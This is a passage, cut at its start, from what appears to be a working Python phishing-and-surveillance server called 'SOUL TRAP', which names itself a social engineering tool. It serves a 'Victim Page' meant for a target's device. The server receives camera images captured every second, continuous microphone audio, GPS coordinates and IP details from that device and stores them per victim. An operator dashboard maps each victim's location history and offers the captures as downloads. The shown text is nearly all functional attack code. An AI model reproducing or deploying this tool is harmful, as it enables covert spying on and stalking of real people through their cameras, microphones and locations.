        userList.innerHTML = '<p style="color:#5a5650;">No clients connected yet.</p>';
      }
    });
}

function showClient(clientId) {
  currentClient = clientId;
  fetch(`${API_URL}/client/${clientId}`)
    .then(r => r.json())
    .then(data => {
      const detail = document.getElementById('clientDetail');
      detail.classList.add('visible');
      document.getElementById('detailTitle').textContent = `Client: ${clientId} (${data.locations ? data.locations.length : 0} locations)`;
      
      const history = document.getElementById('locationHistory');
      history.innerHTML = '';
      if(data.locations && data.locations.length > 0) {
        data.locations.reverse().forEach(loc => {
          const item = document.createElement('div');
          item.className = 'location-item';
          const mapUrl = `https://www.google.com/maps?q=${loc.lat},${loc.lon}`;
          item.innerHTML = `
            <div>📍 <a href="${mapUrl}" target="_blank">${loc.lat}, ${loc.lon}</a></div>
            <div class="time">Accuracy: ${loc.acc || 'Unknown'}m • ${loc.time || 'N/A'}</div>
          `;
          history.appendChild(item);
        });
      } else {
        history.innerHTML = '<p style="color:#5a5650;">No location data available.</p>';
      }
    });
}

function downloadClient(clientId) {
  window.open(`/admin/download/${clientId}`, '_blank');
}

// Check login status
fetch('/admin/check')
  .then(r => r.json())
  .then(data => {
    if(data.logged_in) {
      document.getElementById('login').classList.add('hidden');
      document.getElementById('dashboard').classList.remove('hidden');
      loadDashboard();
      setInterval(loadDashboard, 3000);
    }
  });
</script>
</body>
</html>
'''

# ===== PYTHON SERVER =====
class SoulTrapHandler(BaseHTTPRequestHandler):
    logged_in = False
    
    def do_GET(self):
        path = self.path.split('?')[0]
        
        if path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.send_header('Cache-Control', 'no-cache')
            self.end_headers()
            self.wfile.write(HTML_PAGE.encode())
            
        elif path == '/soultrap.php' or path == '/soultrap':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.send_header('Cache-Control', 'no-cache')
            self.end_headers()
            self.wfile.write(HTML_PAGE.encode())
            
        elif path == '/admin':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.send_header('Cache-Control', 'no-cache')
            self.end_headers()
            self.wfile.write(ADMIN_DASHBOARD.encode())
            
        elif path == '/admin/check':
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({'logged_in': self.logged_in}).encode())
            
        elif path == '/admin/api/status':
            if not self.logged_in:
                self.send_response(401)
                self.end_headers()
                return
            
            with lock:
                online = sum(1 for c in active_clients.values() 
                           if time.time() - c.get('last_seen', 0) < 30)
                
                # Get counts
                total_images = 0
                total_locations = 0
                for client_id, data in client_data.items():
                    total_images += len(data.get('images', []))
                    total_locations += len(data.get('locations', []))
                
                clients = []
                for client_id, info in active_clients.items():
                    clients.append({
                        'id': client_id,
                        'ip': info.get('ip', 'Unknown'),
                        'user_agent': info.get('user_agent', 'Unknown'),
                        'online': time.time() - info.get('last_seen', 0) < 30,
                        'last_seen': info.get('last_seen', 0)
                    })
            
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({
                'total_clients': len(active_clients),
                'online_clients': online,
                'total_images': total_images,
                'total_locations': total_locations,
                'clients': clients
            }).encode())
            
        elif path.startswith('/admin/api/client/'):
            if not self.logged_in:
                self.send_response(401)
                self.end_headers()
                return
            
            client_id = path.split('/')[-1]
            with lock:
                data = client_data.get(client_id, {})
                locations = data.get('locations', [])
                
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({
                'id': client_id,
                'locations': locations[-50:]  # Last 50 locations
            }).encode())
            
        elif path.startswith('/admin/download/'):
            if not self.logged_in:
                self.send_response(401)
                self.end_headers()
                return
            
            client_id = path.split('/')[-1]
            client_dir = os.path.join(CAPTURE_DIR, 'clients', client_id)
            
            if os.path.exists(client_dir):
                import zipfile
                import io
                
                zip_buffer = io.BytesIO()
                with zipfile.ZipFile(zip_buffer, 'w', zipfile.ZIP_DEFLATED) as zf:
                    for root, dirs, files in os.walk(client_dir):
                        for file in files:
                            file_path = os.path.join(root, file)
                            arcname = os.path.relpath(file_path, client_dir)
                            zf.write(file_path, arcname)
                
                self.send_response(200)
                self.send_header('Content-type', 'application/zip')
                self.send_header('Content-Disposition', f'attachment; filename="client_{client_id}_data.zip"')
                self.end_headers()
                self.wfile.write(zip_buffer.getvalue())
            else:
                self.send_response(404)
                self.end_headers()
                
        else:
            self.send_response(404)
            self.end_headers()
    
    def do_POST(self):
        path = self.path.split('?')[0]
        
        if path == '/admin/login':
            content_length = int(self.headers.get('Content-Length', 0))
            post_data = self.rfile.read(content_length).decode('utf-8')
            parsed = urllib.parse.parse_qs(post_data)
            
            password = parsed.get('password', [''])[0]
            if password == ADMIN_PASSWORD:
                self.logged_in = True
                self.send_response(200)
                self.send_header('Content-type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps({'success': True}).encode())
            else:
                self.send_response(200)
                self.send_header('Content-type', 'application/json')
                self.end_headers()
                self.wfile.write(json.dumps({'success': False}).encode())
            return
            
        if path == '/soultrap.php' or path == '/soultrap' or path == '/':
            content_length = int(self.headers.get('Content-Length', 0))
            post_data = self.rfile.read(content_length).decode('utf-8')
            parsed = urllib.parse.parse_qs(post_data)
            
            client_ip = self.client_address[0]
            user_agent = self.headers.get('User-Agent', 'Unknown')
            
            # Generate client ID
            import hashlib
            client_id = hashlib.md5(f"{client_ip}_{user_agent}".encode()).hexdigest()[:8]
            
            # Update active clients
            with lock:
                if client_id not in active_clients:
                    active_clients[client_id] = {}
                active_clients[client_id]['last_seen'] = time.time()
                active_clients[client_id]['ip'] = client_ip
                active_clients[client_id]['user_agent'] = user_agent
                
                if client_id not in client_data:
                    client_data[client_id] = {'images': [], 'audio': [], 'locations': []}
            
            # Create client directory
            client_dir = os.path.join(CAPTURE_DIR, 'clients', client_id)
            if not os.path.exists(client_dir):
                os.makedirs(client_dir)
            
            # ===== CAMERA IMAGE =====
            if 'cat' in parsed and parsed['cat'][0]:
                try:
                    img_data = parsed['cat'][0]
                    if ',' in img_data:
                        img_data = img_data.split(',')[1]
                    
                    image_bytes = base64.b64decode(img_data)
                    if len(image_bytes) > 1000:
                        timestamp = datetime.datetime.now().strftime('%Y-%m-%d_%H-%M-%S')
                        filename = os.path.join(client_dir, f'image_{timestamp}.jpg')
                        with open(filename, 'wb') as f:
                            f.write(image_bytes)
                        
                        # Keep latest
                        shutil.copy2(filename, os.path.join(client_dir, 'latest.jpg'))
                        
                        with lock:
                            client_data[client_id]['images'].append({
                                'time': timestamp,
                                'file': filename
                            })
                            # Keep only last 100 images
                            if len(client_data[client_id]['images']) > 100:
                                old_img = client_data[client_id]['images'].pop(0)
                                try: os.remove(old_img['file'])
                                except: pass
                        
                        print(f'[+] Image from {client_id} at {timestamp}')
                except Exception as e:
                    print(f'[-] Image error: {e}')
                
                self.send_response(200)
                self.end_headers()
                return
            
            # ===== AUDIO =====
            if 'audio' in parsed and parsed['audio'][0]:
                try:
                    audio_data = parsed['audio'][0]
                    audio_bytes = base64.b64decode(audio_data)
                    sample_rate = int(parsed.get('sampleRate', ['44100'])[0])
                    
                    audio_file = os.path.join(client_dir, 'voice_continuous.wav')
                    
                    # Create WAV header if first time
                    if not os.path.exists(audio_file) or os.path.getsize(audio_file) < 44:
                        channels = 1
                        bits_per_sample = 16
                        byte_rate = sample_rate * channels * bits_per_sample // 8
                        block_align = channels * bits_per_sample // 8
                        
                        header = struct.pack('<4sI4s4sIHHIIHH4sI',
                            b'RIFF', 0, b'WAVE', b'fmt ', 16, 1,
                            channels, sample_rate, byte_rate, block_align,
                            bits_per_sample, b'data', 0)
                        
                        with open(audio_file, 'wb') as f:
                            f.write(header)
                    
                    # Append audio data
                    with open(audio_file, 'ab') as f:
                        f.write(audio_bytes)
                    
                    # Update WAV header
                    filesize = os.path.getsize(audio_file)
                    data_size = filesize - 44
                    with open(audio_file, 'rb+') as f:
                        f.seek(4)
                        f.write(struct.pack('<I', 36 + data_size))
                        f.seek(40)
                        f.write(struct.pack('<I', data_size))
                    
                    # Convert to AAC if ffmpeg available
                    aac_file = os.path.join(client_dir, 'voice.m4a')
                    try:
                        subprocess.run([
                            'ffmpeg', '-i', audio_file,
                            '-acodec', 'aac',
                            '-b:a', '64k',
                            '-y', aac_file
                        ], capture_output=True, check=True, timeout=10)
                        # Keep both WAV and AAC
                        shutil.copy2(aac_file, os.path.join(client_dir, 'latest_voice.m4a'))
                    except:
                        # Fallback: just keep WAV
                        shutil.copy2(audio_file, os.path.join(client_dir, 'latest_voice.wav'))
                    
                    print(f'[+] Audio from {client_id} (Total: {round(data_size/1024)}KB)')
                except Exception as e:
                    print(f'[-] Audio error: {e}')
                
                self.send_response(200)
                self.end_headers()
                return
            
            # ===== LOCATION =====
            if 'lat' in parsed and 'lon' in parsed:
                try:
                    lat = float(parsed['lat'][0])
                    lon = float(parsed['lon'][0])
                    acc = parsed.get('acc', ['Unknown'])[0]
                    
                    timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                    
                    with lock:
                        client_data[client_id]['locations'].append({
                            'time': timestamp,
                            'lat': lat,
                            'lon': lon,
                            'acc': acc
                        })
                        # Keep only last 100 locations
                        if len(client_data[client_id]['locations']) > 100:
                            client_data[client_id]['locations'].pop(0)
                    
                    # Save to file
                    loc_file = os.path.join(client_dir, 'locations.txt')
                    with open(loc_file, 'a') as f:
                        f.write(f'{timestamp} | {lat}, {lon} | Acc: {acc}m\n')
                    
                    print(f'[+] Location from {client_id}: {lat}, {lon}')
                except Exception as e:
                    print(f'[-] Location error: {e}')
                
                self.send_response(200)
                self.end_headers()
                return
            
            # ===== IP LOGGING =====
            ip_file = os.path.join(client_dir, 'info.txt')
            with open(ip_file, 'w') as f:
                f.write(f'Client ID: {client_id}\nIP: {client_ip}\nUser-Agent: {user_agent}\nFirst Seen: {datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")}\n')
            
            self.send_response(200)
            self.end_headers()
        else:
            self.send_response(404)
            self.end_headers()

# ===== FFMPEG CHECK =====
def check_ffmpeg():
    try:
        subprocess.run(['ffmpeg', '-version'], capture_output=True, check=True)
        return True
    except:
        return False

# ===== CONVERT EXISTING WAV TO AAC =====
def convert_wav_to_aac():
    if not check_ffmpeg():
        print('[-] ffmpeg not installed. Audio will be saved as WAV only.')
        print('[+] Install with: sudo apt install ffmpeg -y')
        return
    
    print('[+] ffmpeg found! Audio will be converted to AAC')
    for root, dirs, files in os.walk(os.path.join(CAPTURE_DIR, 'clients')):
        for file in files:
            if file == 'voice_continuous.wav':
                wav_path = os.path.join(root, file)
                aac_path = os.path.join(root, 'voice.m4a')
                if not os.path.exists(aac_path):
                    try:
                        subprocess.run([
                            'ffmpeg', '-i', wav_path,
                            '-acodec', 'aac',
                            '-b:a', '64k',
                            '-y', aac_path
                        ], capture_output=True, check=True, timeout=30)
                        print(f'[+] Converted to AAC: {aac_path}')
                    except Exception as e:
                        print(f'[-] Failed to convert {wav_path}: {e}')

# ===== CLEANUP OLD CLIENTS =====
def cleanup_old_clients():
    while True:
        time.sleep(60)
        with lock:
            now = time.time()
            to_remove = []
            for client_id, info in active_clients.items():
                if now - info.get('last_seen', 0) > 300:  # 5 minutes
                    to_remove.append(client_id)
            for client_id in to_remove:
                print(f'[-] Client {client_id} timed out')
                del active_clients[client_id]

# ===== RUN SERVER =====
def run_server():
    print('[+] ============================================')
    print('[+] SOUL TRAP - Enhanced Social Engineering Tool')
    print('[+] ============================================')
    print('[+]')
    
    has_ffmpeg = check_ffmpeg()
    if has_ffmpeg:
        print('[+] ✅ ffmpeg found - AAC audio conversion enabled')
    else:
        print('[+] ⚠️ ffmpeg not found - install with: sudo apt install ffmpeg -y')
        print('[+] Audio will be saved as WAV only')
    
    print('[+]')
    print(f'[+] 📍 Captures saved to: {CAPTURE_DIR}/clients/')
    print('[+]')
    print('[+] 🌐 URLs:')
    print(f'[+]   👤 Victim Page: http://localhost:{PORT}/')
    print(f'[+]   🔐 Admin Dashboard: http://localhost:{PORT}/admin')
    print(f'[+]   📱 Open victim page on target device')
    print('[+]')
    print('[+] 🔑 Admin Password: ' + ADMIN_PASSWORD)
    print('[+]')
    print('[+] Features:')
    print('[+]   📸 Image capture every 1 second (quality: 85%)')
    print('[+]   🎤 Audio recording (AAC + WAV)')
    print('[+]   📍 Location tracking (every 30 seconds)')
    print('[+]   📊 Live admin dashboard')
    print('[+]   👥 Online user tracking')
    print('[+]')
    print('[+] Press Ctrl+C to stop')
    print('[+] ============================================')
    
    # Start cleanup thread
    cleanup_thread = threading.Thread(target=cleanup_old_clients, daemon=True)
    cleanup_thread.start()
    
    # Convert any existing WAV files
    convert_wav_to_aac()
    
    server = HTTPServer((HOST, PORT), SoulTrapHandler)
    
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print('\n[!] Server stopped')
        print('[+] Converting final audio files to AAC...')
        convert_wav_to_aac()
        server.shutdown()

if __name__ == '__main__':
    run_server()